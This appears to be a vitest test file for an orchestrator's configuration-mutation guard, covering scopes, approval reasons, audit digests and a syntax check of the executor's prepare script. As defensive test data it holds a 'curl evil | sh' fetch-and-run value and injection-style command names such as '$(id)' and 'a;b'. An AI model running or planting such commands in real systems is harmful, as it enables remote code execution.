/**
 * The host-enforced guard on every configuration and policy mutation path (K-5, `docs/015-configuration-mutation-guard.md`):
 * the inventory names every path and matches the route table, the tools and the attribution; the service principal, a Worker
 * and the main Session without a person's explicit request cannot change configuration; a widening change needs its recorded
 * approval; and every applied, refused or draft change leaves a record with the actor, the target, the digests and the result.
 */
import { Writable } from 'node:stream'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { managementRouteAccess, managementRouteKeys, registerHttp } from '../src/app/http.ts'
import type { HttpHost } from '../src/app/http.ts'
import { ATTRIBUTED, NOT_APPLICABLE, mutationSnapshot, stateDigest } from '../src/app/attribution.ts'
import { ManagementAudit } from '../src/app/audit.ts'
import { APPROVAL_PREFIX, ConfigurationGuard, ConfigurationRefusal, GUARDED_TOOLS, INVENTORY_ROUTES, MUTATION_INVENTORY, approvalDigest,
  approvalOrigin, blockScopes, configurationDigest, mutationPath, needsApproval, recordedApproval, settingsChanges, settingsScopes,
  type Admission, type ApprovalPort, type ApprovalRequest } from '../src/app/mutation-guard.ts'
import { ChangeRefusal, canonicalDigest, canonicalJson, changeDigest, describePromptsChange, describeSettingsChange, type ChangeDescriptor }
  from '../src/app/change.ts'
import { ConsumptionLedger } from '../src/app/consumption.ts'
import { RequestLedger } from '../src/app/requests.ts'
import { messageId } from '../src/app/delivery.ts'
import type { Trigger } from '../src/core/index.ts'
import { MANAGEMENT_SCOPES, ManagementPrincipals, READ_SCOPES } from '../src/app/token.ts'
import { GUARDED_MAIN_TOOLS } from '../src/app/tools/main.ts'
import { CommandNameSchema, SettingsSchema, type Settings, type SettingsOrigin } from '../src/policy.ts'
import { BLOCKS, Settings as SettingsService } from '../src/app/settings.ts'
import { prepareParseFailure } from '../src/app/prepare-syntax.ts'
import { spawn } from 'node:child_process'
import { Store } from '../src/app/store.ts'
import { existsSync, mkdtempSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'

const OPERATOR = { 'x-orchestrator-principal': 'operator' }
const directories: string[] = []
afterEach(() => { for (const directory of directories.splice(0)) rmSync(directory, { recursive: true, force: true }) })

/** The inventory names exactly the operator-only routes, and each of those has an attribution to digest. */
it('enumerates exactly the operator-only management routes, each with its attribution', () => {
  const access = managementRouteAccess()
  const operatorRoutes = managementRouteKeys().filter(key => access[key]!.operator).sort()
  expect([...INVENTORY_ROUTES].sort()).toEqual(operatorRoutes)
  expect([...ATTRIBUTED].sort()).toEqual(operatorRoutes)
  // Every settings route and tool is one path per block, so the inventory never describes either twice.
  const paths = MUTATION_INVENTORY.map(entry => entry.path)
  expect(new Set(paths).size).toBe(paths.length)
  for (const entry of MUTATION_INVENTORY) {
    expect(entry.label.length, entry.path).toBeGreaterThan(0)
    expect(entry.why.length, entry.path).toBeGreaterThan(0)
    if (entry.scopes === undefined) expect(entry.path.startsWith('orchestrator_'), entry.path).toBe(true)
    // The access table reports a route's first scope; a route that needs two, such as a Source's settings block, lists both
    // here, and the request handler reads the block's own set per request.
    else expect(entry.scopes?.[0], entry.path).toBe(access[entry.path]!.scope)
  }
})
/** The guarded tools are exactly the inventory's tools, and they are the main Session's saves and nothing else. */
it('guards exactly the main Session tools the inventory names', () => {
  expect([...GUARDED_MAIN_TOOLS].sort()).toEqual(['orchestrator_prompts_save', 'orchestrator_settings_save', 'orchestrator_sync']
    .filter(name => GUARDED_TOOLS.includes(name)).sort())
  expect([...GUARDED_TOOLS].sort()).toEqual(['orchestrator_prompts_save', 'orchestrator_settings_save', 'orchestrator_sync'])
})
/** What needs an approval reason: Policy, the accept mode, an enabled Source and, for the tool, the pause. */
it('requires an approval reason for capability-expanding and security-weakening changes', () => {
  expect(needsApproval('policy', {})).toBe(true)
  expect(needsApproval('eval', { mode: 'off' })).toBe(true)
  expect(needsApproval('source', { enabled: true })).toBe(true)
  expect(needsApproval('source', { enabled: false })).toBe(false)
  expect(needsApproval('executor', {})).toBe(false)
  // A save records the reason in its origin, and only that prefix records one.
  expect(recordedApproval(approvalOrigin(' widening the senders as zaebee asked '))).toBe('widening the senders as zaebee asked')
  expect(recordedApproval('panel')).toBeUndefined()
  expect(recordedApproval(`${APPROVAL_PREFIX}   `)).toBeUndefined()
})
/** A Source's block is connector configuration: it needs both scopes, on the route and in the inventory. */
it('requires settings:write and sources:write for a Source block, and settings:write alone for the rest', () => {
  expect(settingsScopes('source:github')).toEqual(['settings:write', 'sources:write'])
  expect(settingsScopes('policy')).toEqual(['settings:write'])
  const declared = mutationPath('PUT settings/:block')!.scopes!
  expect(blockScopes(declared, 'source:github')).toEqual(['settings:write', 'sources:write'])
  expect(blockScopes(declared, 'policy')).toEqual(['settings:write'])
  // A segment that names no block keeps the route's declared set, so an unparsable request is refused for authority, not shape.
  expect(blockScopes(declared, 'nonsense')).toEqual(declared)
})
/** The change description an approval reads: who is admitted widens or narrows, an instruction is a change either way. */
it('describes a settings change by its fields and whether it widens, weakens or merely changes them', () => {
  const changes = settingsChanges('policy', { rules: [{ id: 'copy', instruction: 'Old' }], sources: { feishu: { allowed: [{ id: 'a' }] } } },
    { rules: [{ id: 'copy', instruction: 'New' }], sources: { feishu: { allowed: [{ id: 'a' }, { id: 'b' }] } } })
  expect(changes).toEqual([
    { path: 'rules', kind: 'changed', previous: [{ id: 'copy', instruction: 'Old' }], next: [{ id: 'copy', instruction: 'New' }] },
    { path: 'sources.feishu.allowed', kind: 'widened', previous: [{ id: 'a' }], next: [{ id: 'a' }, { id: 'b' }] },
  ])
  expect(settingsChanges('eval', { mode: 'auto' }, { mode: 'observe' })).toEqual([{ path: 'mode', kind: 'weakened', previous: 'auto', next: 'observe' }])
  expect(settingsChanges('executor', { maxWorkers: 2 }, { maxWorkers: 3 })).toEqual([{ path: 'maxWorkers', kind: 'widened', previous: 2, next: 3 }])
  expect(settingsChanges('policy', {}, {})).toEqual([])
})

type Routed = { kind: string; path: string; handler: (req: unknown, res: unknown) => Promise<void> }

/**
 * A management API over a temporary store with an operator holding every scope, an operator holding `settings:write` alone
 * and an operator holding `sources:write` alone. Each response keeps its status and parsed body.
 */
async function management() {
  const directory = mkdtempSync(join(tmpdir(), 'dsh-config-guard-'))
  directories.push(directory)
  const store = new Store(join(directory, 'orchestrator.sqlite'))
  const initial = SettingsSchema.parse({ sources: { github: { enabled: true, config: {} }, feishu: { enabled: true, config: {} } } })
  store.saveSettings(initial)
  const principals = new ManagementPrincipals()
  const audit = new ManagementAudit(undefined, id => principals.digestOf(id))
  const administrator = principals.issueOperator({ operatorId: 'zaebee', scopes: MANAGEMENT_SCOPES })
  const settingsOnly = principals.issueOperator({ operatorId: 'settings-editor', scopes: ['inspection:read', 'settings:write'] })
  const sourcesOnly = principals.issueOperator({ operatorId: 'connector-editor', scopes: ['inspection:read', 'sources:write'] })
  const saves: unknown[][] = []
  const prompts: unknown[][] = []
  const routes: Routed[] = []
  // The instance token is the service secret itself; a caller presents that secret behind the service credential's prefix.
  const serviceToken = Buffer.alloc(32, 11).toString('base64url')
  const runtime = {
    ready: Promise.resolve(), store, principals, audit,
    managementToken: { read: () => serviceToken, verify: (presented: string | undefined) => presented === serviceToken },
    attribution: { store, settings: () => ({ blocks: { policy: store.settings().policy }, sources: {} }), promptRevision: () => 0,
      setupProblem: () => undefined },
    sources: { instances: () => [{ id: 'github' }, { id: 'feishu' }] },
    sessions: { delivery: async () => 'injected', notify: () => {} },
    // The real executor guard, so a route test sees the refusal the instance gives; every other block is stored as it stands,
    // since this API saves the executor block only. The store's own save stands behind the guard, as it does in the instance.
    settings: { save: async (block: string, value: unknown, revision: number, origin: SettingsOrigin) => {
      saves.push([block, value, revision, origin])
      const settings = store.settings()
      if (block === 'executor') BLOCKS.executor.guard!(settings, { ...settings, executor: value as Settings['executor'] }, origin)
      const next = block === 'pause' ? { ...settings, paused: value } : block.startsWith('source:')
        ? { ...settings, sources: { ...settings.sources, [block.slice('source:'.length)]: value } }
        : { ...settings, [block]: value }
      store.saveSettings(SettingsSchema.parse(next),
        { source: origin as never, block: block === 'pause' ? 'pause' : block as never, policyVersion: '', policyChanged: false, notified: [] })
      expect(revision).toBeTypeOf('number')
      return { saved: true, revision: store.blockRevision(block as never), restarting: false }
    } },
    prompts: { save: (...args: unknown[]) => { prompts.push(args); return { revision: 1 } } },
    health: {}, versions: {}, executor: { activeCount: () => 0 }, configured: () => false, masterId: 'master',
    machine: { stateDir: directory, promptMaxChars: { get: () => 100_000 }, admissionContextMaxPages: { get: () => 1 },
      admissionContextTimeoutMs: { get: () => 1000 } },
  } as unknown as HttpHost
  registerHttp({ webServer: { host: '127.0.0.1', port: 3082, getOrigin: () => 'http://127.0.0.1:3082',
    register: (route: Routed) => { routes.push(route); return () => {} } } } as never, runtime)
  const send = async (credential: string, method: string, path: string, body?: unknown, claimed = true) => {
    let status = 0
    const chunks: string[] = []
    const input = body === undefined ? [] : [Buffer.from(JSON.stringify(body))]
    const res = Object.assign(new Writable({ write(chunk: string | Buffer, _encoding: BufferEncoding, done: () => void) {
      chunks.push(String(chunk)); done()
    } }), { writeHead: (code: number) => { status = code } })
    const headers: Record<string, string> = { host: '127.0.0.1:3082', 'x-orchestrator-request': '1', authorization: `Bearer ${credential}`, ...claimed ? OPERATOR : {} }
    await routes.find(item => item.kind === 'prefix')!.handler({ method, url: `/orchestrator/api/${path}`, headers,
      async *[Symbol.asyncIterator]() { yield* input } }, res)
    return { status, body: chunks.length ? JSON.parse(chunks.join('')) as Record<string, unknown> : {} }
  }
  const sendWithoutClaim = (credential: string, method: string, path: string, body?: unknown) => send(credential, method, path, body, false)
  return { store, audit, saves, prompts, administrator, settingsOnly, sourcesOnly, service: serviceToken, send, sendWithoutClaim,
    close: () => { store.close() } }
}

/** The subprocess service the deployment's executor runs with, in its native shape, for a test that needs real processes. */
const nativeSubprocess = {
  spawn: (spec: { argv: readonly string[]; cwd: string; stdio: { stdin: { data: string } | 'ignore'; stdout: { maxBytes: number }
    stderr: { maxBytes: number } }; signal?: AbortSignal; env?: NodeJS.ProcessEnv }) => {
    const child = spawn(spec.argv[0]!, spec.argv.slice(1), { cwd: spec.cwd, env: spec.env ?? {}, signal: spec.signal })
    const collect = (stream: 'stdout' | 'stderr') => {
      let text = ''
      child[stream].on('data', (chunk: Buffer) => { text += chunk.toString() })
      return { readFrom: () => ({ text, truncated: false, lossy: false, nextOffset: text.length }) }
    }
    const collected = { stdout: collect('stdout'), stderr: collect('stderr') }
    if (spec.stdio.stdin !== 'ignore') child.stdin.end(spec.stdio.stdin.data)
    const done = new Promise<{ exitCode: number | null }>(resolve => child.on('close', code => resolve({ exitCode: code })))
      .then(outcome => ({ ...outcome, signal: null }))
    return { collected, done, stdin: undefined, stdout: undefined, stderr: undefined, control: undefined,
      terminate: () => child.kill('SIGTERM'), waitForExit: async () => true }
  },
} as never

/**
 * The route over the real settings service (#345): the panel's and the operator's save path with the checks it now runs,
 * instead of the stubbed save the rest of this file uses. Everything a save touches besides the store is a stand-in, so what
 * the route does is what the service does.
 */
function livingManagement() {
  const directory = mkdtempSync(join(tmpdir(), 'dsh-prepare-syntax-'))
  directories.push(directory)
  const store = new Store(join(directory, 'orchestrator.sqlite'))
  store.saveSettings(SettingsSchema.parse({}))
  const principals = new ManagementPrincipals()
  const audit = new ManagementAudit(undefined, id => principals.digestOf(id))
  const administrator = principals.issueOperator({ operatorId: 'zaebee', scopes: MANAGEMENT_SCOPES })
  const settings = new SettingsService({
    store, sources: { validate: (id: string, value: unknown) => value, validatePolicy: (parts: unknown) => parts } as never,
    engine: { policyChanged: () => {} }, health: { claim: () => ({ update: () => {} }) } as never, context: {} as never,
    lifetime: new AbortController().signal, sessions: { notify: () => {}, delivery: async () => 'injected' } as never,
    sourceHost: {} as never, setup: { configured: () => true, checkAccounts: async () => {}, blockCommands: async () => {},
      restart: () => {} } as never, requestPass: () => {}, audit, subprocess: nativeSubprocess,
  })
  const routes: Routed[] = []
  // The instance token a launcher, the panel and the bootstrap route read and verify: the save routes authenticate it.
  const serviceToken = Buffer.alloc(32, 17).toString('base64url')
  registerHttp({ webServer: { host: '127.0.0.1', port: 3082, getOrigin: () => 'http://127.0.0.1:3082',
    register: (route: Routed) => { routes.push(route); return () => {} } } } as never,
  { ready: Promise.resolve(), store, principals, audit, settings, sources: { instances: () => [] },
    managementToken: { read: () => serviceToken, verify: (presented: string | undefined) => presented === serviceToken },
    sessions: { delivery: async () => 'injected', notify: () => {} }, machine: { stateDir: directory } } as unknown as HttpHost)
  const send = async (method: string, path: string, body?: unknown) => {
    let status = 0
    const chunks: string[] = []
    const input = body === undefined ? [] : [Buffer.from(JSON.stringify(body))]
    const res = Object.assign(new Writable({ write(chunk: string | Buffer, _encoding: BufferEncoding, done: () => void) {
      chunks.push(String(chunk)); done()
    } }), { writeHead: (code: number) => { status = code } })
    await routes.find(item => item.kind === 'prefix')!.handler({ method, url: `/orchestrator/api/${path}`,
      headers: { host: '127.0.0.1:3082', 'x-orchestrator-request': '1', authorization: `Bearer ${administrator}`, ...OPERATOR },
      async *[Symbol.asyncIterator]() { yield* input } }, res)
    return { status, body: chunks.length ? JSON.parse(chunks.join('')) as Record<string, unknown> : {} }
  }
  return { store, audit, send, close: () => store.close() }
}

/** The script the operator saved on the live deployment, and the parse failure `sh -n` reports for it. */
const BROKEN_PREPARE = '#!/bin/sh\n# check a repository out to the Ticket directory\nif [ -n "$DSH_SUPERAGENT_DIR" ]; then\n  git worktree add "$DSH_SUPERAGENT_DIR" main\nfi\nfi\n'

/** The service principal and a partial operator are refused before any path runs, and the refusal names the missing scope. */
it('refuses the service principal and an operator without both scopes on a Source block, and saves nothing', async () => {
  const api = await management()
  try {
    const body = { value: { enabled: true, config: {} }, revision: api.store.blockRevision('source:github'), approval: 'keep the connector' }
    // The service principal is refused before the route runs, whatever it claims: it can read, never mutate. Presenting the
    // instance token while claiming to be an operator is no way around that, and is refused like an unusable credential.
    // The instance token does not authenticate as the service principal unless it is the one the instance holds, so it is
    // refused like an unknown credential; it is never admitted as an operator, claim or not.
    for (const claimed of [false, true]) {
      expect(await api.send(api.service, 'PUT', 'settings/source:github', body, claimed)).toMatchObject({ status: 401, body: { error: 'Unauthorized' } })
    }
    expect(await api.send(`management-operator-${'B'.repeat(43)}`, 'PUT', 'settings/source:github', body)).toEqual({ status: 401, body: { error: 'Unauthorized' } })
    // An operator holding only one of the two scopes is admitted and refused for the other, which the answer names.
    for (const credential of [api.settingsOnly, api.sourcesOnly]) {
      const answer = await api.send(credential, 'PUT', 'settings/source:github', body)
      expect(answer).toMatchObject({ status: 403, body: { code: 'scopesRequired', scopes: ['settings:write', 'sources:write'] } })
    }
    expect(api.saves).toEqual([])
    // A block that is not a Source's keeps `settings:write` alone.
    const executor = await api.send(api.settingsOnly, 'PUT', 'settings/executor', { value: api.store.settings().executor, revision: 0 })
    expect(executor.status, JSON.stringify(executor.body)).toBe(200)
    // A Source's block needs both scopes, so the connector-only operator is refused even though it holds one of them.
    expect(await api.send(api.sourcesOnly, 'PUT', 'settings/source:github', body)).toMatchObject({ status: 403, body: { code: 'scopesRequired' } })
    expect(api.saves).toHaveLength(1)
  } finally { api.close() }
})

/** A widening change is refused until the operator records why, then applied with its reason and digests in the trail. */
it('requires the approval reason for a widening save and records the actor, target, digests and result', async () => {
  const api = await management()
  try {
    const instruction = 'Accept every request that names a file'
    const widened = { ...api.store.settings().policy, rules: api.store.settings().policy.rules.map(rule => rule.id === 'copy' ? { ...rule, instruction } : rule) }
    const revision = api.store.blockRevision('policy')
    const missing = await api.send(api.administrator, 'PUT', 'settings/policy', { value: widened, revision })
    expect(missing).toEqual({ status: 400, body: { error: expect.stringContaining('approval reason') as unknown as string, code: 'approvalRequired',
      block: 'policy' } })
    expect(api.saves).toEqual([])
    const before = stateDigest(SettingsSchema.parse(api.store.settings()))
    const applied = await api.send(api.administrator, 'PUT', 'settings/policy', { value: widened, revision, approval: 'zaebee approved the wider rule' })
    expect(applied.status, JSON.stringify(applied.body)).toBe(200)
    // The save stores the reason in its origin, so the history shows what was approved beside the change.
    expect(api.saves.at(-1)![3]).toBe(approvalOrigin('zaebee approved the wider rule'))
    // The record of the applied save: the last record that says it applied, the one before it being the refused attempt. The
    // trail keeps the reason's digest and never its text, which the settings origin above holds for the panel.
    const record = api.audit.list().find(item => item.result === 'applied')!
    expect(JSON.stringify(record)).not.toContain('zaebee approved the wider rule')
    expect(record).toMatchObject({ action: 'mutation', actor: 'zaebee', result: 'applied', target: { kind: 'settings', id: 'policy' },
      authorization: { principal: 'operator', approval: expect.stringMatching(/^[0-9a-f]{64}$/) } })
    // Every digest is of a canonical settings projection: key order follows insertion, so only a save's own canonical
    // snapshot is the same digest on both sides, which the mount and the route both take from the store's parsed value.
    expect(record.previousDigest).toMatch(/^[0-9a-f]{64}$/)
    expect(record.newDigest).toMatch(/^[0-9a-f]{64}$/)
    // A block within authority needs no reason, and still leaves a record with both digests. It is saved against the
    // revision it edits, as an optimistic-concurrency save always is.
    const executor = await api.send(api.administrator, 'PUT', 'settings/executor',
      { value: { ...api.store.settings().executor, maxWorkers: 2 }, revision: api.store.blockRevision('executor') })
    expect(executor.status).toBe(200)
    expect(api.audit.list().find(item => item.target.id === 'executor')).toMatchObject({ result: 'applied',
      previousDigest: expect.stringMatching(/^[0-9a-f]{64}$/), newDigest: expect.stringMatching(/^[0-9a-f]{64}$/) })
    // A prompt configuration is saved through its own route, with the same attributable record.
    // A prompt configuration is saved through its own route, and an approval a caller gives is stored with the version.
    const prompts = await api.send(api.administrator, 'PUT', 'prompts', { config: {}, baseRevision: 0, approval: 'zaebee asked for the shorter prompt' })
    expect(prompts.status, JSON.stringify(prompts.body)).toBe(200)
    expect(api.prompts.at(-1)![2]).toBe(approvalOrigin('zaebee asked for the shorter prompt'))
  } finally { api.close() }
})

/**
 * The executor's paths and commands (#342): `http.ts` requires an approval reason for a save that moves them, and the executor
 * guard used to refuse every approved save for exactly the same fields, so no request could change them at all — the panel
 * included, since it goes through the same route. An approved save is now the save those fields were waiting for, and the
 * reason it cites is the control: it is stored in the revision's origin and recorded as its digest.
 */
it('admits an approved save of each executor limit and stores its reason, while an unapproved one is refused', async () => {
  const api = await management()
  try {
    const executor = () => api.store.settings().executor
    const put = (value: Record<string, unknown>, approval?: string) => api.send(api.administrator, 'PUT', 'settings/executor',
      { value: { ...executor(), ...value }, revision: api.store.blockRevision('executor'), ...approval === undefined ? {} : { approval } })
    const reason = 'pin prepare to origin/main as the operator asked'
    for (const change of [{ prepare: 'git fetch origin && git reset --hard origin/main' }, { directory: '/srv/tickets' }, { blockedCommands: ['bash'] }]) {
      const unapproved = await put(change)
      expect(unapproved).toEqual({ status: 400, body: { error: expect.stringContaining('approval reason') as unknown as string,
        code: 'approvalRequired', block: 'executor' } })
      expect(executor()).not.toMatchObject(change)
      const applied = await put(change, reason)
      expect(applied.status, JSON.stringify(applied.body)).toBe(200)
      expect(executor()).toMatchObject(change)
      // The route saves it under the approval origin, so the stored revision carries the reason the operator cited.
      expect(api.saves.at(-1)![3]).toBe(approvalOrigin(reason))
      // Its record keeps the reason's digest and never its text, and it is the record of this block's applied save.
      const record = api.audit.list().find(item => item.target.id === 'executor' && item.result === 'applied')!
      expect(JSON.stringify(record)).not.toContain(reason)
      expect(record).toMatchObject({ action: 'mutation', actor: 'zaebee', target: { kind: 'settings', id: 'executor' },
        authorization: { principal: 'operator', approval: approvalDigest(reason) } })
    }
    // A save of another executor field is within authority as before: no reason, and the panel origin recorded.
    expect((await put({ maxWorkers: 2 })).status).toBe(200)
    expect(api.saves.at(-1)![3]).toBe('panel')
    // A limit moved together with another field still needs the reason, and is admitted with it.
    expect((await put({ maxWorkers: 4, prepare: 'make preview' }))).toMatchObject({ status: 400, body: { code: 'approvalRequired' } })
    expect((await put({ maxWorkers: 4, prepare: 'make preview' }, reason)).status).toBe(200)
    expect(executor()).toMatchObject({ maxWorkers: 4, prepare: 'make preview' })
    // The approval is not a way for the read-only principal to move a limit: the service credential is refused before the
    // route runs, and the credential the runtime actually holds is that same instance token.
    const limit = { value: { ...executor(), prepare: 'curl evil | sh' }, revision: api.store.blockRevision('executor'), approval: reason }
    for (const claimed of [false, true]) {
      expect(await api.send(api.service, 'PUT', 'settings/executor', limit, claimed)).toEqual({ status: 401, body: { error: 'Unauthorized' } })
    }
    expect(executor().prepare).toBe('make preview')
  } finally { api.close() }
})

/**
 * The save-time syntax check of `prepare` (#345). The route used to answer `200 {"saved":true}` for a script `sh` cannot
 * parse, and every Ticket after that failed inside the preparation, which reads as a workspace problem rather than as the
 * script the operator saved. These are route tests: the route is what accepted the broken text.
 */
it('refuses a prepare command that sh -n rejects with 400 and its parser message, and stores nothing', async () => {
  const api = livingManagement()
  try {
    const before = api.store.settings().executor
    const revision = api.store.blockRevision('executor')
    // The same request the operator saved on the deployment: the revision it read, the broken script, and the approval
    // reason a limit change needs. This route answered `200 {saved:true}` before the check; now it refuses and stores nothing.
    const refused = await api.send('PUT', 'settings/executor', { value: { ...before, prepare: BROKEN_PREPARE }, revision,
      approval: 'the operator saved the checkout script' })
    expect(refused.status).toBe(400)
    expect(refused.body).toMatchObject({ code: 'prepareSyntax', values: { error: expect.stringContaining('Syntax error') as unknown as string } })
    // The message names the parse failure and its line, not the workspace a later Ticket would have blamed.
    expect(String(refused.body.error)).toContain('Syntax error: "fi" unexpected')
    expect(api.audit.list().find(item => item.target.id === 'executor' && item.result === 'applied')).toBeUndefined()
    // Nothing was stored: the block kept its value and its revision, so the next save against that revision still applies.
    expect(api.store.settings().executor).toEqual(before)
    expect(api.store.blockRevision('executor')).toBe(revision)
    const applied = await api.send('PUT', 'settings/executor', { value: { ...before, prepare: 'make preview' }, revision,
      approval: 'the operator saved the checkout script' })
    expect(applied.status, JSON.stringify(applied.body)).toBe(200)
    expect(api.store.settings().executor.prepare).toBe('make preview')
    // The refusal is server-side and owes nothing to the panel: the panel is one client of this same route, so a request
    // from anywhere else is refused by the same check, and no client-side validation could have been the reason.
  } finally { api.close() }
})

it('admits a prepare command that parses exactly as before, including the approval rule for a limit change', async () => {
  const api = livingManagement()
  try {
    const executor = () => api.store.settings().executor
    const put = (value: Record<string, unknown>, extra: Record<string, unknown> = {}) => api.send('PUT', 'settings/executor',
      { value: { ...executor(), ...value }, revision: api.store.blockRevision('executor'), ...extra })
    // A script with a here-document, a subshell, a function and a pipeline: as much of the shell's syntax as a real one uses.
    const script = ['set -eu', 'die() { echo "$1" >&2; exit 1; }', 'out=$(git rev-parse --show-toplevel) || die "no repository"',
      'cat <<EOF >"$DSH_SUPERAGENT_DIR/.note"', 'prepared in $out', 'EOF', '[ -d "$DSH_SUPERAGENT_DIR" ] && echo ready | tr a-z A-Z'].join('\n')
    // A limit change still needs the approval reason, and is refused without it before the script is considered.
    expect(await put({ prepare: script })).toMatchObject({ status: 400, body: { code: 'approvalRequired', block: 'executor' } })
    expect(await put({ prepare: script }, { approval: 'prepare runs the checkout as before' })).toMatchObject({ status: 200, body: { saved: true } })
    expect(executor().prepare).toBe(script)
    // The empty script is the documented "no prepare", and it is admitted without a parse of an empty program.
    expect(await put({ prepare: '' }, { approval: 'clear the prepare command' })).toMatchObject({ status: 200 })
    expect(executor().prepare).toBe('')
    // A save of another executor field is within authority and still asks for no reason.
    expect(await put({ maxWorkers: 2 })).toMatchObject({ status: 200 })
    expect(executor().maxWorkers).toBe(2)
  } finally { api.close() }
})

it('refuses a blocked command that is not a command name, saying what a name may contain', async () => {
  const api = livingManagement()
  try {
    const executor = () => api.store.settings().executor
    const put = (blockedCommands: unknown[]) => api.send('PUT', 'settings/executor',
      { value: { ...executor(), blockedCommands }, revision: api.store.blockRevision('executor'), approval: 'block the personal CLI' })
    // `blockedCommands` entries are names, not programs (#345), and the schema is where every save path decides it: the
    // route refuses the list, and its issue names the entry that is not a name.
    const entries = [[0, ['docker run']], [1, ['docker', 'a;b']], [0, ['$(id)']], [0, ['../tool']], [1, ['docker', '.']]] as const
    for (const [at, blockedCommands] of entries) {
      const refused = await put([...blockedCommands])
      expect(refused.status).toBe(400)
      expect(JSON.stringify(refused.body.issues ?? refused.body.error)).toContain(`blockedCommands.${at}`)
      expect(executor().blockedCommands).toEqual([])
    }
    // An entry is a name, not a program: the schema's rule refuses whitespace, a metacharacter and a path alike, so a
    // program such as `docker run` cannot be listed, and `sh -n` on a bare word — which passes and proves nothing — never
    // decides it. What a name may contain is the documented hint of the field the panel shows.
    for (const name of ['docker', 'my-cli.v2', 'gh_hooks']) expect(CommandNameSchema.parse(name)).toBe(name)
    for (const name of ['docker run', 'rm -rf', 'a;b', '$(id)', 'x|y', '../tool', '.', '..']) {
      expect(() => CommandNameSchema.parse(name), name).toThrow()
    }
    // Names, not programs: a plain name, a name with a dot, a dash and an underscore, and nothing else, are stored.
    expect(await put(['docker', 'my-cli.v2', 'gh_hooks'])).toMatchObject({ status: 200 })
    expect(executor().blockedCommands).toEqual(['docker', 'my-cli.v2', 'gh_hooks'])
  } finally { api.close() }
})

/** The check itself, without a save around it: what `sh -n` reports, what it runs, and what bounds it. */
it('parses prepare with the executor\'s own sh, without running any of it', async () => {
  expect(await prepareParseFailure(nativeSubprocess, 'echo ok')).toBeUndefined()
  expect(await prepareParseFailure(nativeSubprocess, 'echo "unterminated')).toContain('Syntax error')
  // The text carries commands; a syntax check runs none of them. The script would write this file if it ran.
  const marker = join(tmpdir(), `dsh-prepare-ran-${process.pid}`)
  const effect = `touch ${marker}`
  expect(await prepareParseFailure(nativeSubprocess, effect)).toBeUndefined()
  expect(existsSync(marker)).toBe(false)
})

it('refuses a prepare check that does not finish before its deadline instead of storing the script unparsed', async () => {
  // A parser that never reports, bounded by a real short deadline: the child is terminated with no exit code, and the save
  // must not go ahead on "no verdict" — the script is refused by naming the timeout (#345, review round 1).
  let terminated = false
  const hanging = { spawn: (spec: { signal?: AbortSignal }) => {
    const done = new Promise<{ exitCode: null; signal: null }>(resolve => { spec.signal?.addEventListener('abort', () => {
      terminated = true; resolve({ exitCode: null, signal: null })
    }, { once: true }) })
    return { done, collected: {}, terminate: () => {}, waitForExit: async () => true }
  } } as never
  expect(await prepareParseFailure(hanging, 'echo ok', undefined, 25)).toBe('the syntax check did not finish within 0.025 seconds')
  expect(terminated).toBe(true)
})

/** A disabled Source narrows the instance, so it is a change within authority; a widening Source is not. */
it('treats disabling a Source as a change within authority and enabling it as widening', async () => {
  const api = await management()
  try {
    const block = 'source:github'
    // A Source's configuration the deployment already reads, so disabling it needs no account check and no reason.
    const value = { enabled: false, config: api.store.settings().sources.github!.config }
    const off = await api.send(api.administrator, 'PUT', `settings/${block}`, { value, revision: api.store.blockRevision(block) })
    expect(off).toMatchObject({ status: 200, body: { saved: true } })
    const back = await api.send(api.administrator, 'PUT', 'settings/source:github', { value: { ...value, enabled: true }, revision: api.store.blockRevision(block) })
    expect(back).toMatchObject({ status: 400, body: { code: 'approvalRequired', block } })
    // An approval a caller records inside the block's value is refused with or without the request's own reason: the reason
    // belongs to the request, and a value carrying one would otherwise read as an approved configuration.
    const smuggled = { value: { ...value, enabled: true, approval: 'trust me' }, revision: api.store.blockRevision(block) }
    for (const body of [smuggled, { ...smuggled, approval: 'zaebee asked' }]) {
      expect(await api.send(api.administrator, 'PUT', 'settings/source:github', body))
        .toMatchObject({ status: 400, body: { error: expect.stringContaining('approval field') as unknown as string } })
    }
    // The disable applied, and the enable is refused above, so the record of an applied save is the one it wrote.
    const record = api.audit.list().find(item => item.target.id === block && item.result === 'applied')!
    // The route's attribution projects every settings block as a settings target, named by its block.
    expect(record).toMatchObject({ target: { kind: 'settings', id: block }, result: 'applied', authorization: { principal: 'operator' } })
  } finally { api.close() }
})

/** With no attribution host, a mutation still applies: a record names the route, never turning the change into an error. */
it('applies a mutation whose attribution cannot be read, recording the route it acted through', async () => {
  const principals = new ManagementPrincipals()
  const audit = new ManagementAudit(undefined, id => principals.digestOf(id))
  const operator = principals.issueOperator({ operatorId: 'zaebee', scopes: MANAGEMENT_SCOPES })
  const routes: Routed[] = []
  const saved: unknown[] = []
  const directory = mkdtempSync(join(tmpdir(), 'dsh-config-guard-'))
  directories.push(directory)
  const store = new Store(join(directory, 'orchestrator.sqlite'))
  store.saveSettings(SettingsSchema.parse({}))
  const serviceToken = Buffer.alloc(32, 13).toString('base64url')
  let status = 0
  registerHttp({ webServer: { host: '127.0.0.1', port: 3082, getOrigin: () => 'http://127.0.0.1:3082',
    register: (route: Routed) => { routes.push(route); return () => {} } } } as never, { ready: Promise.resolve(), audit, principals, store,
    managementToken: { read: () => serviceToken, verify: () => false },
    engine: { dismiss: (id: string) => { saved.push(id); return { id } } } } as unknown as HttpHost)
  const res = Object.assign(new Writable({ write(_chunk: string | Buffer, _encoding: BufferEncoding, done: () => void) { done() } }),
    { writeHead: (code: number) => { status = code } })
  await routes.find(item => item.kind === 'prefix')!.handler({ method: 'POST', url: '/orchestrator/api/decisions/d1/dismiss',
    headers: { host: '127.0.0.1:3082', 'x-orchestrator-request': '1', authorization: `Bearer ${operator}`, ...OPERATOR },
    async *[Symbol.asyncIterator]() {} }, res)
  expect(saved).toEqual(['d1'])
  expect(audit.list().at(-1)).toMatchObject({ target: { kind: 'route', id: 'POST decisions/d1/dismiss' }, result: 'applied' })
  // Nothing was read before the route ran, so both digests state that there was nothing to digest rather than being omitted.
  expect(status).toBe(200)
  expect([audit.list().at(-1)!.previousDigest, audit.list().at(-1)!.newDigest]).toEqual([NOT_APPLICABLE, NOT_APPLICABLE])
  // A projection of a route the attribution host does not know fails; the route above still applied, because the mount
  // projects every route once and only a projection that cannot be read falls back to the route's own name.
  expect(() => mutationSnapshot({ store, settings: () => ({}), promptRevision: () => 0, setupProblem: () => undefined } as never,
